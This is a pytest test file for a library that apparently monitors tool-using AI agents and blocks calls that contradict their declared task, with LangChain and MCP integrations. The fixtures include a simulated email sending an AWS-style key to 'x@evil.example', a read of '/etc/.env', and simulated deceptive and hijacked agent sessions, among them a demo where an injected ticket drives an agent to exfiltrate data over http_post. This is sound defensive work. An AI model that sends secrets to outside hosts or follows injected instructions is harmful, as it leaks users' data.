"""Tool-using agents: simulator, tool mapping, task declarations, the monitor and the framework integrations."""
import asyncio
from dataclasses import dataclass

import numpy as np
import pytest

from agentgait.domains import TOOLAGENT, get_domain
from agentgait.sim import toolagent as TA
from agentgait.toolagent import (
    MandateViolation,
    Tool,
    ToolCallMonitor,
    ToolMap,
    content_sensitivity,
    replay,
    task_declaration,
    task_declaration_from_text,
)

# ----------------------------------------------------------------------------- simulator


def test_simulator_shapes_and_declarations():
    for kind in TA.EVAL_KINDS:
        sessions = TA.generate_eval_sessions(20, kind, seed=1)
        for s in sessions:
            assert s.obs.shape == (TA.HORIZON + 1, TA.OBS_DIM)
            assert s.actions.shape == (TA.HORIZON, TA.ACT_DIM)
            allowed = s.meta["declaration"].allows(TOOLAGENT, s.true_goal[None])[0]
            assert allowed == (kind in ("honest", "concealing")), kind
    hij = TA.generate_eval_sessions(20, "hijacked", seed=2)
    assert all(s.meta["switch_turn"] is not None for s in hij)


def test_training_sessions_carry_per_step_goals():
    from agentgait.train import TransitionDataset
    sessions = TA.generate_training_sessions(30, seed=0)
    d = TransitionDataset.from_sessions(sessions)
    assert len(d) == 30 * TA.HORIZON and d.goal.shape[1] == TA.GOAL_DIM
    changed = [s for s in sessions if np.abs(np.diff(s.meta["step_goals"], axis=0)).sum() > 0]
    assert changed, "re-tasking augmentation should change some goals mid-session"


def test_obs_has_no_conduct_history():
    """The state must not summarise the agent's own past calls (see make_obs)."""
    assert TA.OBS_DIM == TA.CALL_DIM + 1


# ----------------------------------------------------------------------------- tool map


def test_toolmap_features_and_inference():
    tools = ToolMap({"read_file": Tool("read", sensitivity=lambda a: 0.9 if ".env" in a["path"] else 0.3,
                                       in_scope=lambda a: a["path"].startswith("/ws/")),
                     "send_email": Tool("send", external=lambda a: not a["to"].endswith("@acme.com"))})
    x = tools.call_features("read_file", {"path": "/etc/.env"})
    named = dict(zip(TA.CATEGORIES, x[:TA.N_CAT]))
    assert named["read"] == 1 and x[TA.N_CAT] == pytest.approx(0.9) and x[TA.N_CAT + 3] == 0
    y = tools.call_features("send_email", {"to": "x@evil.example", "body": "AKIAABCDEFGHIJKLMNOP"})
    assert y[TA.N_CAT + 1] == 1 and y[TA.N_CAT] == pytest.approx(0.9)        # secret in the payload
    assert tools["grant_role"].category == "admin" and tools["web_search"].category == "search"
    assert tools["upload_to_bucket"].category == "send" and tools.inferred["grant_role"] == "admin"
    with pytest.raises(KeyError):
        ToolMap(infer=False)["anything"]
    with pytest.raises(ValueError):
        Tool("teleport")


def test_content_sensitivity_and_volume_scale():
    assert content_sensitivity("password: hunter2hunter2") == 0.9
    assert content_sensitivity("a@b.com c@d.com e@f.org") == 0.6
    assert content_sensitivity("\n".join(f"{i},c{i}@mail.example" for i in range(30))) == 0.8
    assert content_sensitivity("the weather is nice") == 0.2
    assert TA.volume_score(1_000) == pytest.approx(0.3) and TA.volume_score(10_000_000) == pytest.approx(0.7)


# ----------------------------------------------------------------------------- declarations


def test_task_declarations():
    d = task_declaration("a", ("research", "report"))
    assert set(d.top_set) == {"research", "report"} and d.min_share == pytest.approx(0.8)
    g = np.array([[0.45, 0.0, 0.4, 0.1, 0.05, 0.5], [0.4, 0.0, 0.3, 0.15, 0.15, 0.5]])
    assert d.allows(TOOLAGENT, g).tolist() == [True, False]             # 0.85 vs 0.70 on the named purposes
    d2 = task_declaration_from_text("a", "Summarise the Q3 support tickets and email the summary to the team lead")
    assert set(d2.top_set) == {"research", "report"} and d2.source_text
    d3 = task_declaration_from_text("a", "Esporta i dati di utilizzo sul portale del partner e conferma al cliente")
    assert "transfer" in d3.top_set
    with pytest.raises(ValueError):
        task_declaration_from_text("a", "do your thing")
    with pytest.raises(ValueError):
        task_declaration("a", ("teleport",))


# ----------------------------------------------------------------------------- monitor plumbing (stub verifier)


@dataclass
class _V:
    turn: int
    log_evidence: float
    triggered: bool


@dataclass
class _Inc:
    summary: str = "conduct contradicts the task"


class _Session:
    def __init__(self, trigger_at):
        self.trigger_at, self.t, self.history, self.steps = trigger_at, 0, [], []

    def step(self, action, obs):
        self.t += 1
        self.steps.append((np.asarray(action), np.asarray(obs)))
        v = _V(self.t, float(self.t), self.triggered)
        self.history.append(v)
        return v

    @property
    def triggered(self):
        return self.trigger_at is not None and self.t >= self.trigger_at

    def incident(self):
        return _Inc() if self.triggered else None

    def redeclare(self, d, reason=""):
        self.redeclared = (d, reason)


class _Verifier:
    space = TOOLAGENT
    on_alert = None

    def __init__(self, trigger_at=None):
        self.trigger_at = trigger_at

    def open(self, declaration, obs, session_id=None):
        self.session = _Session(self.trigger_at)
        self.first_obs = obs
        return self.session


def _monitor(trigger_at=None, mode="raise"):
    v = _Verifier(trigger_at)
    m = ToolCallMonitor(v, ToolMap({"read_file": Tool("read"), "send_email": Tool("send")}),
                        task_declaration("a", ("research", "report")), mode=mode)
    return m, v


def test_monitor_feeds_results_and_blocks():
    m, v = _monitor(trigger_at=2)
    assert m.before_call("read_file", {"path": "x"}) is None          # opens the session
    m.after_call("read_file", "a@b.com c@d.com e@f.org " * 2)                 # a few personal records: 0.6
    m.before_call("read_file", {"path": "y"})
    action, obs = v.session.steps[0]
    assert action[0] == pytest.approx(0.6) and action[2] == 0         # result sensitivity reached the model
    assert obs.shape == (TA.OBS_DIM,)
    m.after_call("read_file", error=OSError("denied"))
    with pytest.raises(MandateViolation):
        m.before_call("send_email", {"to": "x", "body": "y"})
    assert m.records[-1].blocked and v.session.steps[-1][0][2] == 1   # the error was reported as such
    assert "BLOCKED" in m.report()


def test_flag_mode_never_raises():
    m, _ = _monitor(trigger_at=1, mode="flag")
    for _ in range(4):
        m.before_call("read_file", {})
        m.after_call("read_file", "ok")
    assert m.triggered and m.incident() is not None


def test_wrap_sync_async_and_missing_after_call():
    m, _ = _monitor(trigger_at=3)

    @m.wrap
    def read_file(path):
        return "data"

    @m.wrap(name="send_email")
    async def send(to, body):
        return None

    read_file("a")
    asyncio.run(send("lead@acme.com", "hi"))
    m.before_call("read_file", {"path": "never reported"})            # no after_call: next call fills a blank
    with pytest.raises(MandateViolation):
        read_file("b")
    assert [r.tool for r in m.records] == ["read_file", "send_email", "read_file", "read_file"]


# ----------------------------------------------------------------------------- the bundled model, end to end


@pytest.mark.skipif(not get_domain("toolagent-v1").checkpoint, reason="no bundled weights")
def test_bundled_model_flags_misuse_not_honest_work():
    from agentgait import IntentVerifier
    v = IntentVerifier.pretrained("toolagent-v1", alpha=0.01)
    blocked = {}
    for kind in ("honest", "deceptive"):
        hits = 0
        for s in TA.generate_eval_sessions(25, kind, seed=31):
            m = ToolCallMonitor(v, ToolMap.passthrough(), s.meta["declaration"])
            hits += replay(m, s) is not None
        blocked[kind] = hits
    assert blocked["honest"] <= 2
    assert blocked["deceptive"] >= 10, blocked


# ----------------------------------------------------------------------------- integrations


def test_langchain_handler_blocks_before_the_tool_runs():
    lc = pytest.importorskip("langchain_core.tools")
    from agentgait.integrations.langchain import GAITCallbackHandler
    m, _ = _monitor(trigger_at=2)
    ran = []

    @lc.tool
    def read_file(path: str) -> str:
        """Read a file."""
        ran.append(path)
        return "contents"

    h = GAITCallbackHandler(m)
    read_file.invoke({"path": "a"}, config={"callbacks": [h]})
    read_file.invoke({"path": "b"}, config={"callbacks": [h]})
    with pytest.raises(MandateViolation):
        read_file.invoke({"path": "c"}, config={"callbacks": [h]})
    assert ran == ["a", "b"] and m.records[0].features and m.records[0].result["volume"] > 0


def _mcp_server(name):
    pytest.importorskip("mcp")
    try:                                         # mcp >= 2
        from mcp.server.mcpserver import MCPServer
        return MCPServer(name)
    except ImportError:                          # mcp 1.x
        from mcp.server.fastmcp import FastMCP
        return FastMCP(name)


def test_mcp_server_tools_are_guarded():
    from agentgait.integrations.mcp import guarded
    m, _ = _monitor(trigger_at=1)
    server = _mcp_server("guarded")

    @server.tool()
    @guarded(m)
    def read_file(path: str) -> str:
        """Read a file."""
        return f"contents of {path}"

    async def go():
        first = await server.call_tool("read_file", {"path": "a"})
        try:
            second = await server.call_tool("read_file", {"path": "b"})
        except Exception as e:  # noqa: BLE001  (mcp 1.x raises ToolError; 2.x returns an error result)
            return first, str(e)
        return first, str(second) if getattr(second, "isError", getattr(second, "is_error", False)) else None

    first, err = asyncio.run(go())
    assert "contents of a" in str(first)
    assert err is not None and "Blocked by GAIT: conduct contradicts" in err


def test_readme_demo_still_blocks_the_hijack():
    """examples/hijacked_agent.py is the README demo: it must keep ending in a block that names the exfiltration."""
    pytest.importorskip("langchain_core")
    import importlib.util
    from pathlib import Path
    spec = importlib.util.spec_from_file_location("hijacked_agent",
                                                  Path(__file__).resolve().parents[1] / "examples" / "hijacked_agent.py")
    ex = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(ex)
    events = list(ex.run())
    end = events[-1]
    assert end["kind"] == "blocked" and end["tool"] == "http_post"
    assert max(end["recovered"], key=end["recovered"].get) == "transfer"
    assert end["start"] is not None and end["start"] >= 4          # not before the injected ticket was read
    honest = [e for e in events if e["kind"] == "call" and e["turn"] <= 4 and e["evidence"] is not None]
    assert all(e["evidence"] < 0 for e in honest)
